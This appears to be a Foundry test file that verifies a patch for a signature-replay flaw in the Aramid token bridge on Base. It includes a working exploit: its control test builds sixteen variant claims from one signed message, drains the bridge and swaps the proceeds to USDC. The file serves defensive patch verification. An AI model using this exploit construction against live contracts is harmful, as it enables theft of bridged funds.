// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.19;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

interface ISwapRouter02 {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

interface IAramidBridgeView {
    function thisChainId() external view returns (uint32);
    function tokens(address token) external view returns (bool);
}

// Patch verification for the Aramid releaseTokens replay (Base, 2026-11-21).
//
// releaseTokens keys the old replay guard on transactions[sourceChainData.chainId][sourceTransactionId].
// The soldiers sign reconstructMessageHash, which packs ExternalChainInfo with abi.encodePacked, so a
// different carve of that tuple changes the chain id key and leaves the signed hash the same.
// The patched runtime (patch/runtime/0xfc7cf....hex) records the signed hash first. It is compiled
// from patch/src/contracts/Bridge.sol with the on-chain compiler settings and etched over the
// implementation the proxy delegatecalls. There is no Playground overlay: the implementation is
// unverified on Basescan.
//
// Run: _shared/run_poc.sh 2026-11-Aramid_exp -vv

contract AramidPatchTest is Test {
    address constant BRIDGE = 0xC7FAA8f8C6D9Dc05ABf3C5aa741a38F9A6d1C263;
    address constant IMPL = 0xfC7cF290Ede96621EE0d99f8000Ee0fE868Fd634;
    IERC20 constant AVOI = IERC20(0xb40C776253c4BbC18A9e635aCC183359e5fa22f9);
    IERC20 constant USDC = IERC20(0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913);
    ISwapRouter02 constant ROUTER = ISwapRouter02(0x2626664c2603336E57B271c5C0b26F421741e481);
    address constant RECIPIENT = 0x99Ed4BeD57855bCCDd1CF2127220C3119ec21Ba4;
    address constant TOKEN = 0xb40C776253c4BbC18A9e635aCC183359e5fa22f9;

    uint64 constant ID = 60973902;
    uint256 constant AMOUNT = 99800100000000;
    uint256 constant N = 16;

    bytes constant SRC =
        hex"435a434243424346594d59374d564d33464832544f5a415856344f435652354946594e51513359415241433453324e43534a5451";
    bytes constant NOTE = hex"6172616d6964";
    bytes constant M =
        hex"5ac48582510000065901323332303737353430374c435032514434554a4336424d5350464a503251515759504d594b53323334484d4e35534254484950474a3553424f56323650584d5754445559";
    bytes constant SIG0 =
        hex"79e8fb7f51e185c64a7de9da476fa20e8ade32965be31a1370183577cf9f6f7f5bd79952f9061db66111c49c362446c6c96485877d3c5bdb3bd52adc475996af1c";
    bytes constant SIG1 =
        hex"ff3b5a809f5417e85984b8d80506e20fe73295a31ffb4e033b65b671482fa36f6c21069ec4f358e45607c6dc745bc4f3669a6bddccbc33547b9a4aeade3f47c91c";

    string constant PATCHED_RUNTIME = "patch/runtime/0xfc7cf290ede96621ee0d99f8000ee0fe868fd634.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8548", 60542657);
    }

    function _applyPatch() internal {
        vm.etch(IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _ks() internal pure returns (uint8[16] memory ks) {
        ks = [10, 16, 15, 14, 13, 12, 11, 9, 8, 7, 6, 5, 4, 3, 2, 1];
    }

    /// Control: the unpatched implementation pays all 16 carves.
    function test_vulnerable_sixteenClaimsDrain() public {
        uint256 bridgeBefore = AVOI.balanceOf(BRIDGE);
        uint256 recipBefore = AVOI.balanceOf(RECIPIENT);
        uint8[16] memory ks = _ks();
        for (uint256 i = 0; i < N; i++) {
            (bool ok,) = BRIDGE.call(_buildClaim(ks[i]));
            require(ok, "constructed claim rejected");
        }
        uint256 drained = AVOI.balanceOf(RECIPIENT) - recipBefore;
        assertEq(bridgeBefore - AVOI.balanceOf(BRIDGE), AMOUNT * N, "bridge drain != 16x claim");
        assertEq(drained, AMOUNT * N, "recipient gain != 16x claim");
        (bool dup,) = BRIDGE.call(_buildClaim(10));
        assertFalse(dup, "verbatim duplicate should revert");

        uint256 toSell = AVOI.balanceOf(RECIPIENT);
        vm.startPrank(RECIPIENT);
        AVOI.approve(address(ROUTER), toSell);
        uint256 usdcOut = ROUTER.exactInputSingle(
            ISwapRouter02.ExactInputSingleParams({
                tokenIn: address(AVOI),
                tokenOut: address(USDC),
                fee: 10000,
                recipient: RECIPIENT,
                amountIn: toSell,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
        vm.stopPrank();
        emit log_named_decimal_uint("vulnerable: aVOI drained", drained, 6);
        emit log_named_decimal_uint("vulnerable: USDC out", usdcOut, 6);
        assertGt(usdcOut, 0, "no USDC extracted");
    }

    /// The same 16 carves against the patched implementation pay once.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 bridgeBefore = AVOI.balanceOf(BRIDGE);
        uint256 recipBefore = AVOI.balanceOf(RECIPIENT);
        uint8[16] memory ks = _ks();
        uint256 paid;
        for (uint256 i = 0; i < N; i++) {
            (bool ok, bytes memory ret) = BRIDGE.call(_buildClaim(ks[i]));
            if (ok) {
                paid++;
            } else {
                assertEq(ret, _err("Transaction ID already processed"), "later carve revert");
            }
        }
        emit log_named_uint("patched: carves that paid", paid);
        emit log_named_decimal_uint("patched: aVOI released", AVOI.balanceOf(RECIPIENT) - recipBefore, 6);
        assertEq(paid, 1, "only one carve may pay");
        assertEq(bridgeBefore - AVOI.balanceOf(BRIDGE), AMOUNT, "bridge paid more than one claim");
        assertEq(AVOI.balanceOf(RECIPIENT) - recipBefore, AMOUNT, "recipient gained more than one claim");

        (bool dup, bytes memory dupRet) = BRIDGE.call(_buildClaim(10));
        assertFalse(dup, "canonical carve must not pay twice");
        assertEq(dupRet, _err("Transaction ID already processed"));
        assertEq(AVOI.balanceOf(RECIPIENT) - recipBefore, AMOUNT, "duplicate changed the recipient balance");
    }

    /// One authorized release still pays exactly once, and the proxy storage still reads.
    function test_patched_canonicalReleasePaysOnce() public {
        IAramidBridgeView bridge = IAramidBridgeView(BRIDGE);
        uint32 chainBefore = bridge.thisChainId();
        bool listedBefore = bridge.tokens(TOKEN);
        assertEq(chainBefore, 8453);
        assertTrue(listedBefore, "aVOI should be a bridge token");

        _applyPatch();
        assertEq(bridge.thisChainId(), chainBefore, "thisChainId moved");
        assertEq(bridge.tokens(TOKEN), listedBefore, "token whitelist moved");

        uint256 bridgeBefore = AVOI.balanceOf(BRIDGE);
        uint256 recipBefore = AVOI.balanceOf(RECIPIENT);
        (bool ok,) = BRIDGE.call(_buildClaim(10));
        assertTrue(ok, "canonical release rejected");
        assertEq(bridgeBefore - AVOI.balanceOf(BRIDGE), AMOUNT, "canonical release amount");
        assertEq(AVOI.balanceOf(RECIPIENT) - recipBefore, AMOUNT, "recipient canonical amount");
        emit log_named_decimal_uint("patched honest: aVOI released", AMOUNT, 6);

        (bool again, bytes memory ret) = BRIDGE.call(_buildClaim(10));
        assertFalse(again, "second canonical release paid");
        assertEq(ret, _err("Transaction ID already processed"));
        (bool other, bytes memory otherRet) = BRIDGE.call(_buildClaim(1));
        assertFalse(other, "non-canonical carve paid after the canonical release");
        assertEq(otherRet, _err("Transaction ID already processed"));
        assertEq(AVOI.balanceOf(RECIPIENT) - recipBefore, AMOUNT, "further carves paid");
        assertEq(bridge.thisChainId(), 8453);
        assertTrue(bridge.tokens(TOKEN));
    }

    function _err(string memory reason) internal pure returns (bytes memory) {
        return abi.encodeWithSignature("Error(string)", reason);
    }

    function _proofRegion(uint256 k) internal pure returns (bytes memory r) {
        r = new bytes(288);
        for (uint256 i = 0; i < 4; i++) r[28 + i] = M[16 - k + i];
        r[63] = 0x80;
        if (k > 10) {
            uint256 backLen = k - 10;
            for (uint256 i = 0; i < backLen; i++) r[64 + i] = M[88 - k + i];
        }
        uint256 frontLen = 16 - k;
        for (uint256 i = 0; i < frontLen; i++) r[96 - frontLen + i] = M[i];
        r[127] = 0xc0;
        r[159] = bytes1(uint8(k));
        for (uint256 i = 0; i < k; i++) r[160 + i] = M[20 - k + i];
        r[223] = bytes1(uint8(68 - k));
        uint256 dl = (68 - k) < 58 ? (68 - k) : 58;
        for (uint256 i = 0; i < dl; i++) r[224 + i] = M[20 + i];
    }

    function _buildClaim(uint256 k) internal pure returns (bytes memory) {
        bytes memory head = abi.encodePacked(
            bytes4(0xef78a1b6),
            bytes32(uint256(ID)),
            bytes32(uint256(0x120)),
            bytes32(uint256(0x180)),
            bytes32(uint256(8453)),
            bytes32(uint256(uint160(TOKEN))),
            bytes32(AMOUNT),
            bytes32(uint256(uint160(RECIPIENT))),
            bytes32(uint256(0x2a0)),
            bytes32(uint256(0x2e0))
        );
        return bytes.concat(head, _dyn(SRC), _proofRegion(k), _dyn(NOTE), _sigs());
    }

    function _dyn(bytes memory x) internal pure returns (bytes memory) {
        uint256 padded = ((x.length + 31) / 32) * 32;
        bytes memory p = new bytes(padded);
        for (uint256 i = 0; i < x.length; i++) p[i] = x[i];
        return bytes.concat(bytes32(x.length), p);
    }

    function _sigs() internal pure returns (bytes memory) {
        return bytes.concat(
            bytes32(uint256(2)),
            bytes32(uint256(0x40)),
            bytes32(uint256(0xc0)),
            _dyn(SIG0),
            _dyn(SIG1)
        );
    }
}
